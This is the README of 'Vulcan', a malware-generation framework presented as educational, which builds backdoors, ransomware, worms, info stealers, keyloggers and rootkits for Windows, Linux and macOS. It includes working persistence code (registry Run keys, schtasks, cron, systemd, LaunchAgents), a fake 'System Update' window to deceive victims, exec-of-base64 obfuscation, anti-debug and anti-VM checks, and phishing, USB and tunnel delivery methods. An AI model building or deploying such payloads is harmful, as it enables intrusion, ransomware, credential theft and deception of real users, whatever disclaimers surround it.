# Vulcan - Advanced Educational Framework

![Version](https://img.shields.io/badge/version-7.9-blue.svg)
![License](https://img.shields.io/badge/license-Educational-orange.svg)
![Platform](https://img.shields.io/badge/platform-Linux%20%7C%20macOS%20%7C%20Windows-lightgrey.svg)

> **⚠️ EDUCATIONAL USE ONLY** - This tool is designed for cybersecurity education, penetration testing training, and authorized security research. Unauthorized use is illegal and unethical.

---

## 📋 Table of Contents

- [Overview](#overview)
- [Features](#features)
- [Installation](#installation)
- [Quick Start](#quick-start)
- [Usage Guide](#usage-guide)
- [Advanced Configuration](#advanced-configuration)
- [Payload Types](#payload-types)
- [Delivery Methods](#delivery-methods)
- [Technical Details](#technical-details)
- [Educational Purpose](#educational-purpose)
- [Legal Disclaimer](#legal-disclaimer)

---

## 🎯 Overview

**Vulcan** (FIRE Framework) is an advanced educational tool designed to demonstrate malware generation techniques, persistence mechanisms, and delivery methods for cybersecurity professionals and researchers. It provides a comprehensive platform for understanding how malicious software operates across different operating systems.

### Key Capabilities

- **Cross-platform payload generation** (Windows, Linux, macOS, Multi-OS)
- **9 different payload types** for educational analysis
- **Advanced evasion techniques** (obfuscation, anti-debug, anti-VM)
- **Multiple persistence mechanisms** (registry, cron, systemd, LaunchAgent, etc.)
- **7 delivery methods** including Cloudflare tunnels
- **Fake GUI social engineering** demonstrations
- **Automatic execution** and persistence setup

---

## ✨ Features

### Core Features

| Feature | Description |
|---------|-------------|
| **Multi-OS Support** | Generate payloads for Windows, Linux, macOS, or auto-detecting Multi-OS variants |
| **Auto-Execution** | Automatic installation and execution with configurable persistence |
| **Fake GUI** | Social engineering demonstrations with fake "System Update" windows |
| **Encryption** | 5 encryption algorithms (AES-256-GCM, ChaCha20, Blowfish, Serpent, Twofish) |
| **Obfuscation** | 5 levels from basic to military-grade |
| **Anti-Analysis** | Anti-debugging and anti-VM detection techniques |
| **Cloudflare Tunnels** | Secure HTTPS delivery via Cloudflare infrastructure |

### Platform-Specific Features

#### Windows
- Registry persistence (HKCU Run keys)
- Startup folder deployment
- WMI event subscriptions
- Scheduled tasks

#### Linux
- Cron jobs
- Systemd services
- Init.d scripts
- Profile modifications

#### macOS
- LaunchAgents
- LaunchDaemons
- Login items
- Cron jobs

---

## 📦 Installation

### Prerequisites

```bash
# Required
python3 >= 3.7
pip/pip3
git (optional)

# Optional (recommended)
upx          # Executable compression
sendmail     # Email delivery
wget/curl    # Cloudflare tunnel downloads
```

### System Requirements

- **OS**: Linux, macOS, or Windows (WSL/MSYS)
- **RAM**: 2GB minimum
- **Disk**: 500MB free space
- **Network**: Internet connection (for dependencies)

### Installation Steps

```bash
# Clone the repository
git clone https://github.com/Akshithsurya/Vulcan.git
cd Vulcan

# Make the script executable
chmod +x vulcan.sh

# Run the tool
./vulcan.sh
```

The script will automatically:
1. Check for required dependencies
2. Create a Python virtual environment
3. Install necessary packages (PyInstaller, cryptography, Flask, etc.)
4. Set up the build environment

---

## 🚀 Quick Start

### Basic Usage

```bash
# Run Vulcan
./vulcan.sh

# Follow the interactive prompts:
# 1. Enter attacker IP (default: 127.0.0.1)
# 2. Enter attacker port (default: 4444)
# 3. Select target OS (Windows/Linux/macOS/Multi-OS)
# 4. Choose payload type (1-9)
# 5. Configure auto-execution and fake GUI
# 6. Select delivery method (optional)
```

### Example: Creating a Multi-OS Backdoor

```bash
./vulcan.sh

# Configuration prompts:
Attacker IP: 192.168.1.100
Attacker Port: 4444
Target OS: 4 (Multi-OS)
Payload Type: 2 (Backdoor)
Auto-Execution: Y
Fake GUI: Y
Persistence: 2 (Startup Folder for Windows)
Delivery Method: 8 (Skip)
```

**Output**: A multi-OS executable that auto-detects the target platform and executes accordingly.

---

## 📖 Usage Guide

### Interactive Configuration

#### 1. Network Configuration

```
Enter attacker IP address [default: 127.0.0.1]: 
Enter attacker port [default: 4444]: 
```

**IP Validation**:
- Validates IPv4 format
- Warns for private IP ranges (10.x, 172.16-31.x, 192.168.x)
- Rejects invalid addresses (0.0.0.0, 255.255.255.255)

**Port Validation**:
- Range: 1-65535
- Warns for reserved ports (22, 80, 443, etc.)

#### 2. Target Operating System

```
SELECT TARGET OPERATING SYSTEM:
1) Windows
2) Linux
3) macOS
4) Multi-OS (auto-detect target OS and execute appropriate payload)
```

**Multi-OS Mode**: Creates a single executable that automatically detects the target OS and executes platform-specific code.

#### 3. Payload Type Selection

See [Payload Types](#payload-types) for detailed descriptions.

#### 4. Auto-Execution Configuration

```
Enable auto-execution on installation? [Y/n]: Y
```

When enabled, payload will:
- Automatically execute on system startup
- Install persistence mechanisms
- Hide from casual observation

**Persistence Methods**:
- **Windows**: Registry, Startup Folder, WMI, Scheduled Tasks
- **Linux**: Cron, Systemd, Init.d, Profile
- **macOS**: LaunchAgent, LaunchDaemon, Login Items

#### 5. Fake GUI Configuration

```
Enable Fake GUI (Social Engineering)? [Y/n]: Y
```

Shows a fake "System Update" window while the payload executes in the background.

### Advanced Configuration

```
Configure advanced options? [y/N]: y
```

**Advanced Options Include**:
- Encryption algorithm selection
- Obfuscation level (1-5)
- Packing method (UPX, MPRESS, Custom)
- Anti-debugging techniques
- Anti-VM detection
- Shellcode injection
- Process hollowing
- Runtime decryption

---

## 🎯 Payload Types

### 1. Bricker (System Destroyer)
**Educational Purpose**: Demonstrates destructive capabilities
- **Behavior**: Simulates system-level damage
- **Techniques**: File system manipulation, boot record modification
- **Use Case**: Understanding ransomware attack vectors

### 2. Backdoor (Remote Access)
**Educational Purpose**: Remote access trojan (RAT) demonstration
- **Behavior**: Establishes reverse connection to attacker
- **Techniques**: Socket programming, command execution
- **Use Case**: Penetration testing and red team exercises

### 3. Ransomware (File Encryptor)
**Educational Purpose**: Encryption-based attacks
- **Behavior**: File encryption with Fernet (symmetric encryption)
- **Techniques**: Cryptography, file traversal, ransom notes
- **Use Case**: Ransomware defense training

### 4. Worm (Network Spreader)
**Educational Purpose**: Network propagation techniques
- **Behavior**: Network scanning and self-replication
- **Techniques**: Port scanning, exploit delivery, lateral movement
- **Use Case**: Network security testing

### 5. Info Stealer (Data Exfiltration)
**Educational Purpose**: Data theft mechanisms
- **Behavior**: Collects system information, credentials, files
- **Techniques**: Registry access, browser data extraction, keylogging
- **Use Case**: Data loss prevention (DLP) testing

### 6. Network Destroyer (DDoS Tool)
**Educational Purpose**: Denial-of-service demonstrations
- **Behavior**: Network traffic generation
- **Techniques**: Packet flooding, amplification attacks
- **Use Case**: Network resilience testing

### 7. Keylogger (Input Capture)
**Educational Purpose**: Keystroke monitoring
- **Behavior**: Records keyboard input
- **Techniques**: Input hooking, clipboard monitoring
- **Use Case**: Endpoint detection and response (EDR) testing

### 8. Rootkit (System Stealth)
**Educational Purpose**: Stealth and evasion techniques
- **Behavior**: Hides processes, files, network connections
- **Techniques**: API hooking, kernel-mode operations
- **Use Case**: Advanced persistent threat (APT) simulation

### 9. Custom Payload Template
**Educational Purpose**: Custom malware development
- **Behavior**: User-defined functionality
- **Techniques**: Modular design, extensible framework
- **Use Case**: Tailored security testing scenarios

---

## 📡 Delivery Methods

### 1. Email Delivery
Generates phishing email templates with attachments.

**Features**:
- HTML email templates
- Convincing social engineering messages
- Attachment handling
- Multiple recipient support

**Configuration**:
```bash
Delivery Method: 1 (Email)
Enter recipient email: target@example.com
```

### 2. USB Drive Preparation
Prepares USB autorun payloads.

**Features**:
- Autorun.inf generation
- Icon spoofing
- Hidden file attributes

### 3. Web Server Hosting
Sets up HTTP server for payload delivery.

**Features**:
- Flask-based web server
- Download portal with fake UI
- Access logging

### 4. Network Distribution
Deploys across network shares.

**Features**:
- SMB/CIFS deployment
- Network scanning
- Batch deployment

### 5. Social Engineering Kit
Creates convincing delivery mechanisms.

**Features**:
- Document bundling
- Icon spoofing
- Fake installers

### 6. Application Bundling
Bundles payload with legitimate software.

**Features**:
- Binary merging
- Execution chaining
- Legitimate app preservation

### 7. Cloudflare Tunnel (HTTPS)
**Most Secure Delivery Method**

Creates an HTTPS download portal via Cloudflare's infrastructure.

**Features**:
- Automatic HTTPS encryption
- No port forwarding required
- Professional download portal
- QR code generation (if qrencode available)
- Access logging

**Usage**:
```bash
Delivery Method: 7 (Cloudflare Tunnel)
Enter local port [default: 8080]: 8080
```

**Generates**:
- Secure HTTPS URL: `https://xxxxx.trycloudflare.com`
- Direct download link: `https://xxxxx.trycloudflare.com/download`
- Tunnel information file with management commands

**Stopping the Tunnel**:
```bash
# Commands provided in tunnel_info.txt
kill <server_pid>
kill <tunnel_pid>
```

---

## 🔧 Technical Details

### Architecture

```
vulcan.sh
├── Environment Setup
│   ├── Dependency Checking
│   ├── Virtual Environment Creation
│   └── Package Installation
├── Configuration Management
│   ├── Interactive Prompts
│   ├── Validation Functions
│   └── Config File Storage
├── Payload Generation
│   ├── Template Selection
│   ├── Code Generation
│   ├── Obfuscation Application
│   └── Anti-Analysis Techniques
├── Compilation
│   ├── PyInstaller Execution
│   ├── Platform-Specific Flags
│   └── Packing/Compression
└── Delivery
    ├── Method Selection
    ├── Packaging
    └── Distribution
```

### Build Process

1. **Environment Initialization**
   - Creates isolated Python virtual environment
   - Installs dependencies (PyInstaller, cryptography, Flask, etc.)
   - Sets up temporary build directories

2. **Payload Template Generation**
   - Selects appropriate template based on payload type
   - Injects configuration (IP, port, persistence method)
   - Adds auto-execution and fake GUI code if enabled

3. **Obfuscation & Evasion**
   - Applies selected obfuscation level
   - Adds anti-debugging checks
   - Implements anti-VM detection

4. **Compilation**
   - PyInstaller creates standalone executable
   - Platform-specific compilation flags
   - Optional UPX compression

5. **Metadata Generation**
   - Creates `.meta` file with build information
   - SHA256 hash calculation
   - Configuration documentation

### Persistence Mechanisms

#### Windows

**Registry Run Key**:
```python
import winreg
key = winreg.HKEY_CURRENT_USER
subkey = "Software\\Microsoft\\Windows\\CurrentVersion\\Run"
with winreg.OpenKey(key, subkey, 0, winreg.KEY_WRITE) as registry_key:
    winreg.SetValueEx(registry_key, "SystemUpdate", 0, winreg.REG_SZ, exe_path)
```

**Startup Folder**:
```python
startup_folder = os.path.join(
    os.environ["ProgramData"],
    "Microsoft", "Windows", "Start Menu", "Programs", "StartUp"
)
shutil.copy2(exe_path, os.path.join(startup_folder, "SystemUpdate.exe"))
```

**WMI Event Subscription** (PowerShell):
```powershell
$filter = Set-WmiInstance -Class __EventFilter -Namespace "root\subscription" ...
$consumer = Set-WmiInstance -Class CommandLineEventConsumer ...
$binding = Set-WmiInstance -Class __FilterToConsumerBinding ...
```

**Scheduled Task**:
```bash
schtasks /create /tn "SystemUpdate" /tr "C:\path\to\payload.exe" /sc onlogon
```

#### Linux

**Cron Job**:
```bash
@reboot /path/to/payload > /dev/null 2>&1
```

**Systemd Service**:
```ini
[Unit]
Description=System Update Service
After=network.target

[Service]
Type=simple
ExecStart=/path/to/payload
Restart=on-failure

[Install]
WantedBy=multi-user.target
```

**Init.d Script**:
```bash
#!/bin/bash
# chkconfig: 35 80 20
# description: System Update Service
```

**Profile Modification**:
```bash
echo '/path/to/payload &' >> /etc/profile.d/system-update.sh
```

#### macOS

**LaunchAgent** (plist):
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN">
<plist version="1.0">
<dict>
    <key>Label</key>
    <string>com.system.update</string>
    <key>ProgramArguments</key>
    <array><string>/path/to/payload</string></array>
    <key>RunAtLoad</key>
    <true/>
</dict>
</plist>
```

**Login Items** (AppleScript):
```applescript
tell application "System Events"
    make login item at end with properties {path:"/path/to/payload"}
end tell
```

### Fake GUI Implementation

Cross-platform implementation using Tkinter:

```python
import tkinter as tk

root = tk.Tk()
root.title("System Update")
root.geometry('300x150')
root.resizable(False, False)

label = tk.Label(root, text="Installing Critical Update...", font=("Arial", 10, "bold"))
label.pack(pady=20)

status = tk.Label(root, text="Please wait...", font=("Arial", 8))
status.pack(pady=5)

root.after(3000, root.destroy)  # Close after 3 seconds
root.mainloop()
```

**Platform-Specific Fallbacks**:
- **Linux**: Checks for X11 display, falls back to terminal messages
- **macOS**: Uses native Tkinter support
- **Windows**: Full GUI support

### Obfuscation Levels

**Level 1 - Basic**: Variable/function renaming
```python
def _a1b2c3(): pass  # Original: def execute_payload()
```

**Level 2 - Intermediate**: Enhanced renaming + whitespace removal

**Level 3 - Advanced**: Hex encoding
```python
"\x68\x65\x6c\x6c\x6f"  # "hello"
```

**Level 4 - Professional**: Base64 encoding
```python
import base64
exec(base64.b64decode("aW1wb3J0IG9z"))
```

**Level 5 - Military Grade**: Compression + Base64
```python
import zlib, base64
exec(zlib.decompress(base64.b64decode("...")))
```

### Anti-Analysis Techniques

**Anti-Debugging**:
```python
def check_debugger():
    debuggers = ['gdb', 'lldb', 'strace', 'ltrace']
    for debugger in debuggers:
        if os.system(f'pgrep -f {debugger} > /dev/null 2>&1') == 0:
            return True
    return False
```

**Timing Checks**:
```python
start = time.time()
time.sleep(0.1)
if (time.time() - start) > 0.15:  # Debugger slowdown detected
    sys.exit(0)
```

**Anti-VM Detection**:
```python
vm_indicators = ['/proc/vz', '/proc/xen', '/dev/virtio-ports']
vm_vendors = ['vmware', 'virtualbox', 'qemu', 'kvm']
vm_mac_prefixes = ['00:0c:29', '00:1c:14', '08:00:27', '00:50:56']
```

---

## 📚 Educational Purpose

### Learning Objectives

Vulcan is designed to teach:

1. **Malware Analysis Fundamentals**
   - Understanding malware lifecycle
   - Persistence mechanisms
   - Evasion techniques

2. **Cross-Platform Development**
   - Platform-specific APIs
   - OS detection and adaptation
   - Multi-OS binary creation

3. **Security Testing**
   - Penetration testing methodologies
   - Red team operations
   - Security awareness training

4. **Defensive Strategies**
   - Malware detection techniques
   - Endpoint protection
   - Behavioral analysis

### Use Cases

- **Cybersecurity Training**: Hands-on malware analysis
- **Penetration Testing**: Authorized security assessments
- **Research**: Academic study of malware techniques
- **Red Team Exercises**: Simulated attacks for defense testing
- **Security Awareness**: Demonstrating attack vectors to stakeholders

---

## ⚖️ Legal Disclaimer

### Important Notices

**THIS TOOL IS FOR EDUCATIONAL PURPOSES ONLY**

- ✅ **Authorized use**: Security research, penetration testing with permission, educational environments
- ❌ **Unauthorized use**: Deploying without permission, real-world attacks, malicious intent

### Legal Compliance

Users must:
1. Obtain **written authorization** before any security testing
2. Comply with **local, state, and federal laws**
3. Follow **ethical hacking guidelines** (SANS, EC-Council, etc.)
4. Use only in **controlled environments** (labs, VMs, authorized networks)
5. **Never deploy** on production systems without permission

### Liability

- The developers assume **NO LIABILITY** for misuse
- Users are **solely responsible** for their actions
- Unauthorized use may result in **criminal prosecution**
- This tool is provided **"AS IS"** without warranty

### Reporting

If you discover vulnerabilities or have security concerns, please report responsibly to the repository maintainers.

---

## 🤝 Contributing

Contributions are welcome! Please:

1. Fork the repository
2. Create a feature branch
3. Submit a pull request with clear documentation
4. Follow coding standards
5. Include educational use cases

---

## 📧 Support

- **Issues**: [GitHub Issues](https://github.com/Akshithsurya/Vulcan/issues)
- **Discussions**: [GitHub Discussions](https://github.com/Akshithsurya/Vulcan/discussions)
- **Documentation**: This wiki

---

## 📜 License

Educational use only. See LICENSE file for details.

---

## 🔖 Version History

**v7.9** (Current)
- Cloudflare tunnel HTTPS delivery
- Cross-platform auto-execution
- Fake GUI social engineering
- Enhanced multi-OS support
- Fixed indentation issues
- Improved error handling

---

**Built with ❤️ for cybersecurity education**

*Remember: With great power comes great responsibility. Use this knowledge ethically.*